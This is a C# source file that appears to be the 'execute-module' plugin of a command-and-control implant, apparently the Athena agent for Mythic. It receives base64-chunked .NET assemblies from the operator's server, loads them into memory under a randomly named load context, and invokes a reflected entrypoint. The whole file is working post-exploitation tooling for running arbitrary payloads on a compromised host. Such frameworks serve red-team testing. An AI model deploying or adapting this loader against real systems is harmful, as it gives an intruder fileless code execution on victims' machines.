using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using execute_module;
using System.Collections.Concurrent;
using System.IO;
using System.Reflection;
using System.Runtime.Loader;
using System.Text.Json;
using System.Text.Json.Serialization;

namespace Agent
{
    internal sealed class ExecuteModuleOutput
    {
        [JsonPropertyName("module")]
        public string Module { get; set; } = string.Empty;

        [JsonPropertyName("entrypoint")]
        public string Entrypoint { get; set; } = string.Empty;

        [JsonPropertyName("executed")]
        public bool Executed { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(ExecuteModuleOutput))]
    internal partial class ExecuteModuleJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IFilePlugin
    {
        public string Name => "execute-module";
        private IMessageManager messageManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private IAgentConfig config { get; set; }
        private AssemblyLoadContext assemblyLoadContext = new AssemblyLoadContext(Misc.RandomString(10));
        //Name, Module
        private ConcurrentDictionary<string, ExecModuleArgs> module_tasks = new ConcurrentDictionary<string, ExecModuleArgs>();
        private ConcurrentDictionary<string, AthenaModule> modules = new ConcurrentDictionary<string, AthenaModule>();
        private ConcurrentDictionary<string, List<byte>> uploadBuffers = new ConcurrentDictionary<string, List<byte>>();
        private ConcurrentDictionary<string, ServerUploadJob> uploadJobs { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.tokenManager = tokenManager;
            this.config = config;
            uploadJobs = new ConcurrentDictionary<string, ServerUploadJob>();
        }

        public async Task Execute(ServerJob job)
        {
            ExecModuleArgs? args;
            try
            {
                args = WireJson.Deserialize<ExecModuleArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse args: {e.Message}", "invalid_arguments");
                return;
            }

            if (args is null || string.IsNullOrEmpty(args.name))
            {
                messageManager.WriteError(job.task.id, "Failed to parse args.", "invalid_arguments");
                return;
            }

            //The operator indicated that the module has already been loaded
            if (string.IsNullOrEmpty(args.file))
            {
                this.module_tasks[job.task.id] = args;
                if (!this.modules.TryGetValue(args.name, out var loadedMod) || loadedMod is null)
                {
                    this.module_tasks.TryRemove(job.task.id, out _);
                    messageManager.WriteError(job.task.id, "Module not loaded.", "module_not_loaded");
                    return;
                }

                string entrypoint = string.IsNullOrEmpty(args.entrypoint)
                    ? loadedMod.entrypoint
                    : args.entrypoint;

                var (executed, error) = this.ExecuteModule(args.name, entrypoint, job.task.id);
                this.module_tasks.TryRemove(job.task.id, out _);

                if (!executed)
                {
                    messageManager.WriteError(job.task.id, error ?? "Failed to execute module.", "execution_error");
                    return;
                }

                messageManager.WriteJson(
                    job.task.id,
                    new ExecuteModuleOutput
                    {
                        Module = args.name,
                        Entrypoint = entrypoint,
                        Executed = true,
                    },
                    ExecuteModuleJsonContext.Default.ExecuteModuleOutput);
            }
            //Start new module loading process
            else
            {
                this.module_tasks[job.task.id] = args;

                ServerUploadJob uploadJob = new ServerUploadJob(job, config.chunk_size);
                uploadJob.file_id = args.file;
                uploadJob.chunk_num = 1;

                if (!uploadJobs.TryAdd(job.task.id, uploadJob))
                {
                    this.module_tasks.TryRemove(job.task.id, out _);
                    messageManager.WriteError(job.task.id, "Failed to add job to tracker", "tracker_error");
                    return;
                }

                this.uploadBuffers[job.task.id] = new List<byte>();

                messageManager.AddTaskResponse(new UploadTaskResponse
                {
                    task_id = job.task.id,
                    upload = new UploadTaskResponseData
                    {
                        chunk_size = uploadJob.chunk_size,
                        chunk_num = uploadJob.chunk_num,
                        file_id = uploadJob.file_id,
                        full_path = string.Empty,
                    },
                    user_output = string.Empty
                }.ToJson());
            }
        }

        public async Task HandleNextMessage(ServerTaskingResponse response)
        {
            ServerUploadJob? uploadJob = this.GetJob(response.task_id);

            //Did we get an upload job
            if (uploadJob is null)
            {
                messageManager.WriteError(response.task_id, "Failed to get job", "job_not_found");
                return;
            }

            //Did user request cancellation of the job?
            if (uploadJob.cancellationtokensource.IsCancellationRequested)
            {
                messageManager.WriteError(response.task_id, "Cancellation Requested", "cancelled");
                this.CompleteUploadJob(response.task_id);
                return;
            }

            //Update the chunks required for the upload
            if (uploadJob.total_chunks == 0)
            {
                if (response.total_chunks == 0)
                {
                    this.CompleteUploadJob(response.task_id);
                    messageManager.WriteError(response.task_id, "Failed to get number of chunks", "invalid_chunks");
                    return;
                }

                uploadJob.total_chunks = response.total_chunks; //Set the number of chunks provided to us from the server
            }

            //Did we get chunk data?
            if (String.IsNullOrEmpty(response.chunk_data)) //Handle our current chunk
            {
                this.CompleteUploadJob(response.task_id);
                messageManager.WriteError(response.task_id, "No chunk data received.", "missing_chunk_data");
                return;
            }

            if (!this.module_tasks.TryGetValue(uploadJob.task.id, out var moduleArgs))
            {
                messageManager.WriteError(response.task_id, "Failed to find module task metadata.", "missing_metadata");
                this.CompleteUploadJob(response.task_id);
                return;
            }

            string module_name = moduleArgs.name;

            //Write the chunk data to our per-task upload buffer
            byte[] decodedChunk;
            try
            {
                decodedChunk = Convert.FromBase64String(response.chunk_data);
            }
            catch (FormatException ex)
            {
                messageManager.WriteError(response.task_id, $"Failed to decode chunk data: {ex.Message}", "invalid_base64");
                this.CompleteUploadJob(response.task_id);
                return;
            }

            if (decodedChunk.Length == 0 || !this.HandleNextChunk(decodedChunk, response.task_id))
            {
                messageManager.WriteError(response.task_id, "Failed to process message.", "chunk_processing_failed");
                this.CompleteUploadJob(response.task_id);
                return;
            }

            //Increment chunk number for tracking
            uploadJob.chunk_num++;

            //Prepare response to Mythic
            UploadTaskResponse ur = new UploadTaskResponse()
            {
                task_id = response.task_id,
                status = $"Processed {uploadJob.chunk_num}/{uploadJob.total_chunks}",
                upload = new UploadTaskResponseData
                {
                    chunk_num = uploadJob.chunk_num,
                    file_id = uploadJob.file_id,
                    chunk_size = uploadJob.chunk_size,
                    full_path = uploadJob.path
                }
            };

            //Check if we're done
            if (response.chunk_num == uploadJob.total_chunks)
            {
                byte[] moduleBytes = Array.Empty<byte>();
                if (this.uploadBuffers.TryRemove(response.task_id, out var buffer))
                {
                    lock (buffer)
                    {
                        moduleBytes = buffer.ToArray();
                    }
                }

                string entrypoint = moduleArgs.entrypoint ?? string.Empty;
                AthenaModule mod = new AthenaModule()
                {
                    name = module_name,
                    entrypoint = entrypoint,
                    fContent = new List<byte>(moduleBytes),
                };
                this.modules[module_name] = mod;

                var (executed, error) = this.ExecuteModule(module_name, entrypoint, response.task_id);
                string statusJson = JsonSerializer.Serialize(
                    new ExecuteModuleOutput
                    {
                        Module = module_name,
                        Entrypoint = entrypoint,
                        Executed = executed,
                        Error = executed ? null : (error ?? "Failed to execute module."),
                    },
                    ExecuteModuleJsonContext.Default.ExecuteModuleOutput);

                ur = new UploadTaskResponse()
                {
                    task_id = response.task_id,
                    upload = new UploadTaskResponseData
                    {
                        file_id = uploadJob.file_id,
                        full_path = uploadJob.path,
                    },
                    user_output = statusJson,
                    status = executed ? string.Empty : "error",
                    completed = true
                };
                this.CompleteUploadJob(response.task_id);
            }

            //Return response
            messageManager.AddTaskResponse(ur.ToJson());
        }
        private bool HandleNextChunk(byte[] bytes, string task_id)
        {
            if (!this.uploadBuffers.TryGetValue(task_id, out var buffer) || buffer is null)
            {
                return false;
            }
            lock (buffer)
            {
                buffer.AddRange(bytes);
            }
            return true;
        }

        private ServerUploadJob? GetJob(string task_id)
        {
            return this.uploadJobs.TryGetValue(task_id, out var job) ? job : null;
        }

        private (bool Executed, string? Error) ExecuteModule(string module_name, string entrypoint, string task_id)
        {
            if (!this.modules.TryGetValue(module_name, out var mod) || mod is null)
            {
                return (false, "Module not loaded.");
            }

            try
            {
                if (mod.asm is null)
                {
                    byte[] contentBytes;
                    lock (mod.fContent)
                    {
                        if (mod.fContent.Count == 0)
                        {
                            return (false, "Module content is empty.");
                        }
                        contentBytes = mod.fContent.ToArray();
                    }
                    using var ms = new MemoryStream(contentBytes);
                    mod.asm = assemblyLoadContext.LoadFromStream(ms);
                }

                MethodInfo? method = FindMethodInNamespace(mod.asm, entrypoint);

                if (method is null)
                {
                    return (false, $"Entrypoint '{entrypoint}' not found.");
                }

                if (!module_tasks.TryGetValue(task_id, out var taskArgs))
                {
                    return (false, "Module task metadata not found.");
                }

                method.Invoke(null, new object[] { task_id, taskArgs.GetArgs(), messageManager });
                return (true, null);
            }
            catch (Exception e)
            {
                return (false, e.ToString());
            }
        }

        /// <summary>
        /// Complete and remove the upload job from our tracker
        /// </summary>
        /// <param name="task_id">The task ID of the upload job to complete</param>
        private void CompleteUploadJob(string task_id)
        {
            uploadJobs.TryRemove(task_id, out _);
            uploadBuffers.TryRemove(task_id, out _);
            module_tasks.TryRemove(task_id, out _);
            this.messageManager.CompleteJob(task_id);
        }

        private static MethodInfo? FindMethodInNamespace(Assembly assembly, string  methodName)
        {
            // Search for the method in all types
            MethodInfo? targetMethod = null;

            foreach (Type type in assembly.GetTypes())
            {
                foreach(var method in type.GetMethods())
                {
                    if (method.Name.Contains(methodName))
                    {
                        return type.GetMethod(method.Name, BindingFlags.Public | BindingFlags.Static);
                    }
                }
                targetMethod = type.GetMethod(methodName, BindingFlags.Public | BindingFlags.Static);

                //// Check if the method exists and matches the desired signature
                //if (targetMethod != null)
                //{
                //    return targetMethod;
                //}
            }
            return null;
        }
    }
}
